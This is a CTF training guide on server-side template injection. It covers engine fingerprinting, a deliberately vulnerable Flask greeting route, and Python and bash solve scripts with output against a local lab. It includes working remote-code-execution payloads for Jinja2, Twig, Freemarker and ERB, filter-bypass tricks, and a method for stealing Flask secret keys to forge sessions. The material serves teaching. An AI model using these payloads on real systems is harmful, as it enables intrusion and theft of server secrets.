# Server-Side Template Injection (SSTI)

> **Category:** Web · Server-side · **Difficulty:** Intermediate · **Lab demo:** `solves/s21_ssti.py` (verified ✔, Flask/Jinja2)
> **Related:** [10 XSS](../../challenge-types/cross-site-scripting/README.md) (both reflect input; SSTI evaluates it) · [20 Command injection](../../challenge-types/command-injection/README.md)
> **Practice first:** exercise W21 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** User input becomes part of a **template's source** (instead of being passed as data), so template syntax like `{{ … }}` is evaluated on the server. Template engines can reach the host language, which gives remote code execution.
- **Objective:** Detect evaluation, identify the engine, escalate to file read or RCE.
- **Concepts:** Template engines (Jinja2, Twig, Freemarker, ERB, Handlebars, EJS, Velocity), object introspection (Python `__class__`, `__globals__`), sandbox escapes.
- **Why organisers use it:** It's very common in Flask CTFs and teaches language internals.
- **Difficulty:** Intermediate (classic payloads) to Advanced (filtered characters, sandbox).

## Recognition
- **Signals:** Your input is reflected (name, greeting, error message, email preview, PDF/invoice template); `{{7*7}}` renders as **49**; a Flask/Werkzeug banner; error traces mentioning `jinja2`, `TemplateSyntaxError`, `freemarker`, `Twig`.
- **Descriptions:** "Personalised greetings", "Customise your invoice template", "Email preview", "We render your profile nicely".
- **Different from XSS:** XSS executes in the browser; SSTI computes on the server. `{{7*7}}` → `49` is server-side computation.

## Prerequisites
- **Essential: detection and fingerprinting.**

| Probe | Jinja2 (Python) | Twig (PHP) | Freemarker (Java) | ERB (Ruby) | Smarty |
|---|---|---|---|---|---|
| `{{7*7}}` | 49 | 49 | (error) | (literal) | 49 |
| `{{7*'7'}}` | **7777777** | **49** | — | — | — |
| `${7*7}` | literal | literal | **49** | literal | — |
| `<%= 7*7 %>` | literal | literal | — | **49** | — |
| `{7*7}` | literal | literal | — | — | **49** |

- **Essential: Jinja2 path to `os`.** Objects reachable in templates expose Python internals:
  - `{{config}}` (Flask config: often holds `SECRET_KEY`)
  - `{{cycler.__init__.__globals__.os.popen('id').read()}}`
  - `{{lipsum.__globals__['os'].popen('id').read()}}`
  - `{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}`
  - generic: `{{''.__class__.__mro__[1].__subclasses__()}}`, then find `subprocess.Popen` by index
- **Helpful:** Twig RCE `{{['id']|filter('system')}}`; Freemarker `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`; ERB `<%= `id` %>`; EJS options pollution.
- **Advanced:** Filter bypasses: `|attr('__class__')`, `request.args` to smuggle blocked strings, `\x5f` for `_`, `{% %}` statements when `{{` is blocked, `{%print(...)%}`.

## Tools
| Tool | Use | Command |
|---|---|---|
| Burp Repeater / curl | Probes and payloads (URL-encode `{`, `}`, `'`) | `curl -G --data-urlencode "name={{7*7}}" http://t/greet` |
| `response_analyzer.py` | Run the fingerprint grid at once | `-p '{{7*7}}' -p "{{7*'7'}}" -p '${7*7}' -p '<%= 7*7 %>'` |
| SSTImap | Automated detect and exploit (many engines) | `python3 sstimap.py -u 'http://t/greet?name=x'` |
| PayloadsAllTheThings / HackTricks SSTI pages | Engine-specific payloads | — |

### Scripts and automation
- **Fingerprint grid** (the toolkit tests confirm that `{{7*7}}` is flagged `LEN` against an `abc` baseline on this lab; the other probes are the standard grid from C):
  ```bash
  python3 response_analyzer.py "http://t/greet?name=FUZZ" -p abc -p '{{7*7}}' -p "{{7*'7'}}" \
    -p '${7*7}' -p '<%= 7*7 %>' -p '{7*7}' -p '#{7*7}' --show-body 80
  ```
- **Jinja2 RCE one-liner (URL-safe via curl):**
  ```bash
  curl -sG --data-urlencode "name={{cycler.__init__.__globals__.os.popen('ls -la').read()}}" http://t/greet
  ```

## Solving workflow
1. **Find reflections** of your input on the server-rendered page (not client-side).
2. **Polyglot probe:** `${{<%[%'"}}%\.` causes errors in most engines. Then send the specific grid from C.
3. **Fingerprint the engine** using the distinguishing probes (`{{7*'7'}}`: 7777777 = Jinja2, 49 = Twig).
4. **Read context objects first** (cheap, high value): Jinja2 `{{config}}`, `{{request.environ}}`; Twig `{{_self}}`, `{{app.request.server.all|join(',')}}`.
5. **Escalate to RCE** with the engine's path to command execution.
6. **Locate and read the flag** (`ls`, `cat`); the working directory is the app's directory.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Get a personalised greeting! Try `/greet?name=YourName`."* Target: `http://localhost:5000/greet`.

**Vulnerable code** (string concatenation *into the template source*):
<!-- BEGIN lab-source routes/injection.py:greet -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/greet")
def greet():
    name = request.args.get("name", "guest")
    return render_template_string("<h1>Hello " + name + "!</h1>")
```
<!-- END lab-source routes/injection.py:greet -->

**Solve script:**
<!-- BEGIN demo-code s21 -->
_File: `challenges/web/scripts/lab/solves/s21_ssti.py`_

```python
"""21 Server-side template injection (Jinja2): detect, fingerprint, reach os.popen."""
import html
import requests
from common import BASE, step, show, find_flag, done


def greet(name):
    return html.unescape(requests.get(f"{BASE}/greet", params={"name": name}).text)


step("Detect: arithmetic inside template delimiters")
show("{{7*7}}", greet("{{7*7}}"))
step("Fingerprint: {{7*'7'}} gives 7777777 in Jinja2 but 49 in Twig; then check for Flask's config")
show("{{7*'7'}}", greet("{{7*'7'}}"))
show("{{config.__class__}}", greet("{{config.__class__}}"))
step("Jinja2 confirmed. cycler.__init__.__globals__ exposes the os module")
payload = "{{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}}"
out = greet(payload)
show("payload", payload)
show("response", out)
done(find_flag(out))
```
<!-- END demo-code s21 -->

**Actual output:**
<!-- BEGIN demo-output s21 -->
```text
$ python3 solves/s21_ssti.py
[*] Detect: arithmetic inside template delimiters
    {{7*7}}: <h1>Hello 49!</h1>
[*] Fingerprint: {{7*'7'}} gives 7777777 in Jinja2 but 49 in Twig; then check for Flask's config
    {{7*'7'}}: <h1>Hello 7777777!</h1>
    {{config.__class__}}: <h1>Hello <class 'flask.config.Config'>!</h1>
[*] Jinja2 confirmed. cycler.__init__.__globals__ exposes the os module
    payload: {{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}}
    response: <h1>Hello FLAG{jinja_globals_lead_to_os}
!</h1>
[+] FLAG: FLAG{jinja_globals_lead_to_os}
```
<!-- END demo-output s21 -->

**Interpretation:** `{{7*7}}` → `49` confirms evaluation. `{{7*'7'}}` → `7777777` means string repetition, so Python/Jinja2 (Twig would print 49). `config.__class__` → `flask.config.Config` confirms Flask. `cycler` is a Jinja2 global whose `__init__.__globals__` dict includes the `os` module, so `os.popen()` ran `cat` and the flag appeared in the greeting.

**Why it works:** `render_template_string("<h1>Hello " + name + "!</h1>")` makes the user's text part of the template program. The safe version passes data separately: `render_template_string("<h1>Hello {{ name }}!</h1>", name=name)`, which autoescapes it.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s21 -->
_File: `challenges/web/scripts/lab/solves/s21_ssti.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 21 SSTI from a Kali terminal: {{7*7}} and {{7*'7'}} fingerprint Jinja2, then reach os.popen via cycler's globals.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/greet
for p in '{{7*7}}' "{{7*'7'}}"; do echo "$p -> $(curl -s -G $U --data-urlencode "name=$p" | grep -o 'Hello[^<]*' | head -1)"; done
curl -s -G $U --data-urlencode "name={{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}}" | tee /tmp/wk/w21 | grep -o 'FLAG{[^}]*}' | head -1
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w21 | head -1)"
```
<!-- END demo-kali s21 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s21 -->
```text
$ bash solves/s21_ssti.sh
{{7*7}} -> Hello 49!
{{7*'7'}} -> Hello 7777777!
FLAG{jinja_globals_lead_to_os}
[+] FLAG: FLAG{jinja_globals_lead_to_os}
```
<!-- END demo-kali-output s21 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Confusing XSS with SSTI:** `<b>` rendering bold is XSS; only arithmetic evaluation proves SSTI.
- **URL encoding:** `{`, `}`, `'` and `+` must be encoded. Use `--data-urlencode` or `params=` in requests.
- **Payload copied for the wrong engine:** fingerprint first.
- **`_` or `.` filtered:** use `|attr("\x5f\x5fclass\x5f\x5f")` or `request.args.x` tricks (I).
- **Sandboxed Jinja2 (`SandboxedEnvironment`):** classic payloads fail; look for exposed objects with dangerous methods instead.
- **Dead end:** arithmetic never evaluates in any syntax. Not SSTI; it may be client-side templating (AngularJS CSTI → [13](../../challenge-types/dom-based-xss/README.md)).

### Advanced techniques and variations
- **Smuggle blocked strings via request parameters:** `{{request|attr(request.args.a)}}&a=__class__`.
- **No `{{`:** `{% if config.__class__ %}1{% endif %}` for blind boolean tests, or `{%print(…)%}`.
- **Blind SSTI:** time (`{{cycler.__init__.__globals__.os.popen('sleep 5').read()}}`) or out-of-band (`curl`).
- **Flask `SECRET_KEY` via `{{config}}`:** forge session cookies ([07](../../challenge-types/cookie-and-session-analysis/README.md)) even without RCE.
- **Node engines:** Handlebars (prototype-access gadgets), EJS/Pug options injection via prototype pollution ([31](../../challenge-types/prototype-pollution/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | reflected input; `{{7*7}}` → 49; Flask/Werkzeug |
| **First 3 actions** | `{{7*7}}` · `{{7*'7'}}` (7777777 = Jinja2 / 49 = Twig) · `{{config}}` |
| **Tools** | Burp, curl `--data-urlencode`, response_analyzer.py grid, SSTImap |
| **Key payloads** | Jinja2 `{{cycler.__init__.__globals__.os.popen('id').read()}}` · Twig `{{['id']\|filter('system')}}` · Freemarker `${"freemarker.template.utility.Execute"?new()("id")}` |
| **Next steps** | RCE → read flag · config secrets → forge sessions |
| **Pitfalls** | XSS vs SSTI confusion, encoding, wrong-engine payloads |
